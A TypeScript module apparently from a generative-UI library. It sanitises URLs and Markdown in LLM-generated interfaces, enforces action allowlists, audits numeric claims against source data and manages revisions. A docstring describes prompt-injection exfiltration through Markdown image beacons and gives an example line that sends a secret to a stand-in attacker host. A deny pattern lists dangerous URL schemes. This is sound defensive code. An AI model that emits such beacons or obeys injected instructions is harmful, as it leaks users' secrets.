/**
 * OpenUI Production Security, Data-Integrity Auditor, Stream Anti-Flicker Gate,
 * Bounded Autofix Loop, and User-Facing Revision Stack (`@svadmin/surface/openui`).
 */

import type { OpenUIActionInvocation, OpenUIActionSlotContract } from './openui-compact.js';
import { areChartDataRefsResolved } from './openui-lang-v1.js';
import { mergeOpenUIStatements } from './openui-multiturn.js';
import { sanitizeOpenUIProgramLines, type OpenUISanitizerIssue } from './openui-reliability.js';
import type { SurfaceParamValues } from './reactive-params.js';
import type { JsonObject, SurfaceCatalog, SurfaceSpec } from './types.js';

export interface SanitizeOpenUIUrlOptions {
  /** Allow relative same-origin paths (`/orders/123` or `#details`). Default `true`. */
  readonly allowRelative?: boolean;
  /** Allow `mailto:` links for action/markdown links (never for image `src`). Default `true`. */
  readonly allowMailto?: boolean;
  /** Optional explicit origin allowlist (`["https://app.example.com"]`). When set, external origins outside this list are blocked. */
  readonly allowedOrigins?: readonly string[];
}

export interface SanitizedOpenUIUrlResult {
  readonly ok: boolean;
  readonly url: string | null;
  readonly rel: 'noopener noreferrer';
  readonly blockedReason?: string;
}

const DANGEROUS_SCHEME_RE = /^\s*(?:javascript|data|vbscript|file|blob|filesystem|about):/iu;

function stripAsciiControlChars(value: string): string {
  let out = '';
  for (let i = 0; i < value.length; i += 1) {
    const code = value.charCodeAt(i);
    if (code > 0x1f && code !== 0x7f) out += value.charAt(i);
  }
  return out;
}

/**
 * Strict URL allowlist guard for `@OpenUrl`, Markdown hyperlinks, and image `src` attributes.
 * Blocks `javascript:`, `data:`, `vbscript:`, `file:`, `blob:`, protocol-relative `//host`,
 * and unapproved external origins, always returning `rel="noopener noreferrer"`.
 */
export function sanitizeOpenUIUrl(
  rawUrl: string,
  options: SanitizeOpenUIUrlOptions = {},
): SanitizedOpenUIUrlResult {
  const cleaned = stripAsciiControlChars(rawUrl).trim();
  if (!cleaned) {
    return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: 'empty_url' };
  }
  if (DANGEROUS_SCHEME_RE.test(cleaned)) {
    return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: 'dangerous_scheme' };
  }
  if (cleaned.startsWith('//')) {
    return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: 'protocol_relative_disallowed' };
  }

  const allowRelative = options.allowRelative ?? true;
  if (cleaned.startsWith('/') || cleaned.startsWith('#') || cleaned.startsWith('./')) {
    if (!allowRelative) {
      return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: 'relative_url_disallowed' };
    }
    return { ok: true, url: cleaned, rel: 'noopener noreferrer' };
  }

  try {
    const parsed = new URL(cleaned);
    const protocol = parsed.protocol.toLowerCase();
    if (protocol === 'mailto:') {
      if (!(options.allowMailto ?? true)) {
        return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: 'mailto_disallowed' };
      }
      return { ok: true, url: cleaned, rel: 'noopener noreferrer' };
    }
    if (protocol !== 'https:') {
      return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: `disallowed_protocol:${protocol}` };
    }
    if (options.allowedOrigins && options.allowedOrigins.length > 0) {
      const normalizedAllowed = new Set(options.allowedOrigins.map((o) => o.toLowerCase().replace(/\/+$/u, '')));
      if (!normalizedAllowed.has(parsed.origin.toLowerCase())) {
        return {
          ok: false,
          url: null,
          rel: 'noopener noreferrer',
          blockedReason: `origin_not_allowlisted:${parsed.origin}`,
        };
      }
    }
    return { ok: true, url: parsed.toString(), rel: 'noopener noreferrer' };
  } catch {
    return { ok: false, url: null, rel: 'noopener noreferrer', blockedReason: 'malformed_url' };
  }
}

export interface SanitizeMarkdownBeaconsOptions {
  /** Allowed origins for Markdown `![alt](url)` images. Empty array blocks ALL external image beacons! Default `[]`. */
  readonly allowedImageOrigins?: readonly string[];
  /** Allowed origins for Markdown `[label](url)` links (if omitted, any `https:`/`mailto:`/relative link is allowed). */
  readonly allowedLinkOrigins?: readonly string[];
}

export interface SanitizedMarkdownResult {
  readonly markdown: string;
  readonly strippedImageBeacons: readonly string[];
  readonly strippedUnsafeLinks: readonly string[];
}

/**
 * Defends against Prompt-Injection Data Exfiltration via Markdown image beacons
 * (`![x](https://attacker.tld/exfil?secret=...)`) and `javascript:` links inside LLM-generated UI text.
 */
export function sanitizeOpenUIMarkdownUrls(
  markdown: string,
  options: SanitizeMarkdownBeaconsOptions = {},
): SanitizedMarkdownResult {
  const strippedImageBeacons: string[] = [];
  const strippedUnsafeLinks: string[] = [];
  const allowedImageOrigins = options.allowedImageOrigins ?? [];

  // 1. Sanitize Markdown images `![alt](url)` first (supports 1-level balanced parens in URLs)
  let next = markdown.replace(/!\[([^\]]*)\]\(((?:\([^)\s]*\)|[^()\s])+)(?:\s+"[^"]*")?\)/gu, (_full, alt: string, rawUrl: string) => {
    const check = sanitizeOpenUIUrl(rawUrl, {
      allowRelative: true,
      allowMailto: false,
      ...(allowedImageOrigins.length > 0 ? { allowedOrigins: allowedImageOrigins } : {}),
    });
    // If allowedImageOrigins is empty, block all external https: image beacons (only relative assets allowed)
    const isExternalHttps = check.ok && check.url !== null && /^https:/iu.test(check.url);
    if (!check.ok || (allowedImageOrigins.length === 0 && isExternalHttps)) {
      strippedImageBeacons.push(rawUrl);
      return alt ? `[Image blocked: ${alt}]` : '[Image blocked]';
    }
    return `![${alt}](${check.url})`;
  });

  // 2. Sanitize Markdown links `[text](url)` (negative lookbehind for `!`, supports 1-level balanced parens)
  next = next.replace(/(?<!!)\[([^\]]+)\]\(((?:\([^)\s]*\)|[^()\s])+)(?:\s+"[^"]*")?\)/gu, (_full, label: string, rawUrl: string) => {
    const check = sanitizeOpenUIUrl(rawUrl, {
      allowRelative: true,
      allowMailto: true,
      ...(options.allowedLinkOrigins ? { allowedOrigins: options.allowedLinkOrigins } : {}),
    });
    if (!check.ok || !check.url) {
      strippedUnsafeLinks.push(rawUrl);
      return label;
    }
    return `[${label}](${check.url})`;
  });

  return {
    markdown: next,
    strippedImageBeacons,
    strippedUnsafeLinks,
  };
}

export interface RuntimeActionSlotPolicy extends OpenUIActionSlotContract {
  /** Optional allowlist of `@Run` target IDs permitted on this slot. */
  readonly allowedRunTargets?: readonly string[];
  /** Optional allowed origins when `@OpenUrl` is invoked from this slot. */
  readonly allowedUrlOrigins?: readonly string[];
}

/**
 * Runtime enforcement for restricted OpenUI action slots (closing OpenUI 1.0's prompt-only slot restriction gap).
 */
export function enforceRuntimeActionSlotAllowlist(
  slotName: string,
  policy: RuntimeActionSlotPolicy,
  steps: readonly OpenUIActionInvocation[],
): { readonly ok: true } | { readonly ok: false; readonly reason: string } {
  const allowedSet = new Set(policy.allowedActions);
  for (const step of steps) {
    if (!allowedSet.has(step.action)) {
      return {
        ok: false,
        reason: `Action "${step.action}" is denied at runtime by slot "${slotName}" (allowed: ${policy.allowedActions.join(', ')})`,
      };
    }
    if (step.action === '@Run' && policy.allowedRunTargets && policy.allowedRunTargets.length > 0) {
      const target = typeof step.args[0] === 'string' ? step.args[0].trim() : '';
      if (!policy.allowedRunTargets.includes(target)) {
        return {
          ok: false,
          reason: `@Run target "${target}" is not allowlisted on slot "${slotName}"`,
        };
      }
    }
    if (step.action === '@OpenUrl') {
      const rawUrl = typeof step.args[0] === 'string' ? step.args[0] : '';
      const urlCheck = sanitizeOpenUIUrl(rawUrl, {
        ...(policy.allowedUrlOrigins ? { allowedOrigins: policy.allowedUrlOrigins } : {}),
      });
      if (!urlCheck.ok) {
        return {
          ok: false,
          reason: `@OpenUrl blocked on slot "${slotName}": ${urlCheck.blockedReason ?? 'invalid_url'}`,
        };
      }
    }
  }
  return { ok: true };
}

export { areChartDataRefsResolved };

export interface DataIntegrityAuditOptions {
  /** Grounded source/tool records keyed by sourceId. */
  readonly sourceData: Readonly<Record<string, unknown>>;
  /** Optional `@` computed values evaluated on the client. */
  readonly computedValues?: Readonly<Record<string, unknown>>;
  /** Relative/absolute rounding tolerance when matching derived aggregates (default `0.02`). */
  readonly tolerance?: number;
}

export interface UngroundedNumericClaim {
  readonly widgetId: string;
  readonly propPath: string;
  readonly rawText: string;
  readonly claimedNumber: number;
}

export interface DataIntegrityAuditReport {
  readonly ok: boolean;
  readonly integrityScore: number;
  readonly totalClaims: number;
  readonly verifiedClaims: number;
  readonly ungroundedClaims: readonly UngroundedNumericClaim[];
}

function collectGroundedNumbers(
  sourceData: Readonly<Record<string, unknown>>,
  computedValues: Readonly<Record<string, unknown>> = {},
): number[] {
  const grounded = new Set<number>([0, 1, 100]);

  const visit = (val: unknown, depth: number): void => {
    if (depth > 8 || val === null || val === undefined) return;
    if (typeof val === 'number' && Number.isFinite(val)) {
      grounded.add(val);
      return;
    }
    if (typeof val === 'string') {
      const cleaned = val.replace(/[$,%\s,]/gu, '');
      if (/^-?\d+(?:\.\d+)?$/u.test(cleaned)) {
        const parsed = Number(cleaned);
        if (Number.isFinite(parsed)) grounded.add(parsed);
      }
      return;
    }
    if (Array.isArray(val)) {
      grounded.add(val.length);
      const numericCols = new Map<string, number[]>();
      for (const item of val) {
        visit(item, depth + 1);
        if (item && typeof item === 'object' && !Array.isArray(item)) {
          for (const [k, cell] of Object.entries(item as Record<string, unknown>)) {
            if (typeof cell === 'number' && Number.isFinite(cell)) {
              const list = numericCols.get(k) ?? [];
              list.push(cell);
              numericCols.set(k, list);
            }
          }
        }
      }
      // Pre-compute standard column aggregates (sum, avg, min, max) so honest summaries pass!
      for (const nums of numericCols.values()) {
        if (nums.length === 0) continue;
        const sum = nums.reduce((a, b) => a + b, 0);
        const avg = sum / nums.length;
        grounded.add(sum);
        grounded.add(avg);
        grounded.add(avg * 100);
        grounded.add(Math.min(...nums));
        grounded.add(Math.max(...nums));
      }
      return;
    }
    if (typeof val === 'object') {
      for (const nested of Object.values(val as Record<string, unknown>)) {
        visit(nested, depth + 1);
      }
    }
  };

  visit(sourceData, 0);
  visit(computedValues, 0);
  return [...grounded];
}

const CLAIM_NUMBER_RE = /(?<![A-Za-z0-9_-])(?:\$|¥|€)?(-?\d{1,3}(?:,\d{3})+|-?\d+)(?:\.(\d+))?(%?)(?![A-Za-z0-9_-])/gu;
const DATE_OR_CODE_LIKE_RE = /\b20\d{2}-\d{2}(?:-\d{2})?\b|\bv\d+\.\d+(?:\.\d+)?\b/gu;

/**
 * Verifies every literal numerical claim displayed in KPI/callout/text props of an OpenUI `SurfaceSpec`
 * against recorded tool/source payloads and client `@` computed values (Vendo Genbench Data-Integrity gate).
 */
export function auditOpenUIDataIntegrity(
  spec: SurfaceSpec,
  options: DataIntegrityAuditOptions,
): DataIntegrityAuditReport {
  const tolerance = options.tolerance ?? 0.02;
  const grounded = collectGroundedNumbers(options.sourceData, options.computedValues);
  const isBacked = (n: number): boolean =>
    grounded.some((g) => Math.abs(g - n) <= Math.max(tolerance, Math.abs(g) * tolerance));

  const ungroundedClaims: UngroundedNumericClaim[] = [];
  let totalClaims = 0;
  let verifiedClaims = 0;

  const inspectText = (widgetId: string, propPath: string, text: string): void => {
    const scrubbed = text.replace(DATE_OR_CODE_LIKE_RE, ' ');
    for (const match of scrubbed.matchAll(CLAIM_NUMBER_RE)) {
      const intPart = (match[1] ?? '').replace(/,/gu, '');
      const decPart = match[2] ? `.${match[2]}` : '';
      const num = Number(`${intPart}${decPart}`);
      if (!Number.isFinite(num)) continue;
      totalClaims += 1;
      if (isBacked(num)) {
        verifiedClaims += 1;
      } else {
        ungroundedClaims.push({
          widgetId,
          propPath,
          rawText: match[0],
          claimedNumber: num,
        });
      }
    }
  };

  for (const widget of spec.widgets) {
    for (const [propKey, propVal] of Object.entries(widget.props)) {
      if (propKey === 'appearance' || propKey === 'id' || propKey === 'field' || propKey === 'valueField' || propKey === 'labelField') {
        continue;
      }
      if (typeof propVal === 'number' && Number.isFinite(propVal)) {
        totalClaims += 1;
        if (isBacked(propVal)) verifiedClaims += 1;
        else {
          ungroundedClaims.push({
            widgetId: widget.id,
            propPath: propKey,
            rawText: String(propVal),
            claimedNumber: propVal,
          });
        }
      } else if (typeof propVal === 'string') {
        inspectText(widget.id, propKey, propVal);
      }
    }
  }

  const integrityScore = totalClaims === 0 ? 1 : verifiedClaims / totalClaims;
  return {
    ok: ungroundedClaims.length === 0,
    integrityScore,
    totalClaims,
    verifiedClaims,
    ungroundedClaims,
  };
}

export interface BoundedAutofixOptions {
  readonly catalog: SurfaceCatalog;
  readonly validateProgram: (program: string) => readonly string[];
  readonly repairWithModel?: (brokenProgram: string, errors: readonly string[], attempt: number) => Promise<string>;
  /** Maximum model repair attempts after stream completes (clamped to `1..2`, default `2`). */
  readonly maxAttempts?: number;
}

export interface BoundedAutofixResult {
  readonly status: 'already_valid' | 'fixed_locally' | 'fixed_by_repair' | 'fix_failed';
  readonly program: string;
  readonly attemptsUsed: number;
  readonly localIssues: readonly OpenUISanitizerIssue[];
  readonly remainingErrors: readonly string[];
}

/**
 * Stream-end bounded Autofix loop: runs zero-cost local sanitizer first, and invokes
 * at most 1-2 bounded repair passes only when validation errors still remain at stream end.
 */
export async function runBoundedOpenUIAutofix(
  rawProgram: string,
  options: BoundedAutofixOptions,
): Promise<BoundedAutofixResult> {
  const initialErrors = options.validateProgram(rawProgram);
  if (initialErrors.length === 0) {
    return {
      status: 'already_valid',
      program: rawProgram,
      attemptsUsed: 0,
      localIssues: [],
      remainingErrors: [],
    };
  }

  const localSanitized = sanitizeOpenUIProgramLines(rawProgram, { catalog: options.catalog });
  const postLocalErrors = options.validateProgram(localSanitized.program);
  if (postLocalErrors.length === 0) {
    return {
      status: 'fixed_locally',
      program: localSanitized.program,
      attemptsUsed: 0,
      localIssues: localSanitized.issues,
      remainingErrors: [],
    };
  }

  if (!options.repairWithModel) {
    return {
      status: 'fix_failed',
      program: localSanitized.program,
      attemptsUsed: 0,
      localIssues: localSanitized.issues,
      remainingErrors: postLocalErrors,
    };
  }

  const cap = Math.max(1, Math.min(2, options.maxAttempts ?? 2));
  let workingProgram = localSanitized.program;
  let workingErrors = postLocalErrors;

  for (let attempt = 1; attempt <= cap; attempt += 1) {
    const candidate = await options.repairWithModel(workingProgram, workingErrors, attempt);
    const cleaned = sanitizeOpenUIProgramLines(candidate, { catalog: options.catalog }).program;
    const errs = options.validateProgram(cleaned);
    workingProgram = cleaned;
    workingErrors = errs;
    if (errs.length === 0) {
      return {
        status: 'fixed_by_repair',
        program: cleaned,
        attemptsUsed: attempt,
        localIssues: localSanitized.issues,
        remainingErrors: [],
      };
    }
  }

  return {
    status: 'fix_failed',
    program: workingProgram,
    attemptsUsed: cap,
    localIssues: localSanitized.issues,
    remainingErrors: workingErrors,
  };
}

export interface OpenUIRevisionEntry {
  readonly revision: number;
  readonly program: string;
  readonly timestampMs: number;
  readonly label: string;
  readonly addedIdentifiers: readonly string[];
  readonly updatedIdentifiers: readonly string[];
  readonly deletedIdentifiers: readonly string[];
  readonly savedParams: SurfaceParamValues;
  readonly savedFormDrafts: Readonly<Record<string, JsonObject>>;
}

export interface OpenUIRevisionStack {
  getCurrent(): OpenUIRevisionEntry | null;
  getHistory(): readonly OpenUIRevisionEntry[];
  canUndo(): boolean;
  commitFull(
    program: string,
    state?: { readonly label?: string; readonly params?: SurfaceParamValues; readonly formDrafts?: Readonly<Record<string, JsonObject>> },
  ): OpenUIRevisionEntry;
  commitDelta(
    deltaProgram: string,
    state?: { readonly label?: string; readonly params?: SurfaceParamValues; readonly formDrafts?: Readonly<Record<string, JsonObject>> },
  ): OpenUIRevisionEntry;
  rollbackTo(
    revision: number,
    options?: { readonly preserveCurrentDrafts?: boolean },
  ): OpenUIRevisionEntry | null;
}

/**
 * User-facing Artifact Revision Stack: tracks multi-turn OpenUI patches and allows 1-click
 * rollback to any earlier revision while optionally preserving user-entered `$params` & form drafts.
 */
export function createOpenUIRevisionStack(initialProgram?: string): OpenUIRevisionStack {
  const entries: OpenUIRevisionEntry[] = [];
  let activeIndex = -1;
  let nextRevisionNumber = 1;

  const stack: OpenUIRevisionStack = {
    getCurrent: () => (activeIndex >= 0 ? (entries[activeIndex] ?? null) : null),
    getHistory: () => [...entries],
    canUndo: () => activeIndex > 0,
    commitFull(program, state) {
      const trimmed = program.trim();
      const current = stack.getCurrent();
      if (current && current.program === trimmed) return current;
      if (activeIndex < entries.length - 1) {
        entries.splice(activeIndex + 1);
      }
      const entry: OpenUIRevisionEntry = {
        revision: nextRevisionNumber++,
        program: trimmed,
        timestampMs: Date.now(),
        label: state?.label ?? (entries.length === 0 ? 'Initial surface' : `Revision ${nextRevisionNumber - 1}`),
        addedIdentifiers: [],
        updatedIdentifiers: [],
        deletedIdentifiers: [],
        savedParams: { ...(current?.savedParams ?? {}), ...(state?.params ?? {}) },
        savedFormDrafts: { ...(current?.savedFormDrafts ?? {}), ...(state?.formDrafts ?? {}) },
      };
      entries.push(entry);
      activeIndex = entries.length - 1;
      return entry;
    },
    commitDelta(deltaProgram, state) {
      const current = stack.getCurrent();
      if (!current) {
        return stack.commitFull(deltaProgram, state);
      }
      const merged = mergeOpenUIStatements(current.program, deltaProgram);
      if (activeIndex < entries.length - 1) {
        entries.splice(activeIndex + 1);
      }
      const summaryParts: string[] = [];
      if (merged.addedIdentifiers.length > 0) summaryParts.push(`+${merged.addedIdentifiers.join(',')}`);
      if (merged.updatedIdentifiers.length > 0) summaryParts.push(`~${merged.updatedIdentifiers.join(',')}`);
      if (merged.deletedIdentifiers.length > 0) summaryParts.push(`-${merged.deletedIdentifiers.join(',')}`);

      const entry: OpenUIRevisionEntry = {
        revision: nextRevisionNumber++,
        program: merged.mergedProgram,
        timestampMs: Date.now(),
        label: state?.label ?? (summaryParts.join(' ') || `Patch r${nextRevisionNumber - 1}`),
        addedIdentifiers: merged.addedIdentifiers,
        updatedIdentifiers: merged.updatedIdentifiers,
        deletedIdentifiers: merged.deletedIdentifiers,
        savedParams: { ...current.savedParams, ...(state?.params ?? {}) },
        savedFormDrafts: { ...current.savedFormDrafts, ...(state?.formDrafts ?? {}) },
      };
      entries.push(entry);
      activeIndex = entries.length - 1;
      return entry;
    },
    rollbackTo(revision, options) {
      const targetIdx = entries.findIndex((e) => e.revision === revision);
      if (targetIdx < 0) return null;
      const current = stack.getCurrent();
      const target = entries[targetIdx];
      if (!target) return null;
      activeIndex = targetIdx;
      if (options?.preserveCurrentDrafts ?? true) {
        const hydrated: OpenUIRevisionEntry = {
          ...target,
          savedParams: { ...target.savedParams, ...(current?.savedParams ?? {}) },
          savedFormDrafts: { ...target.savedFormDrafts, ...(current?.savedFormDrafts ?? {}) },
        };
        entries[targetIdx] = hydrated;
        return hydrated;
      }
      return target;
    },
  };

  if (initialProgram && initialProgram.trim()) {
    stack.commitFull(initialProgram, { label: 'Initial surface' });
  }
  return stack;
}
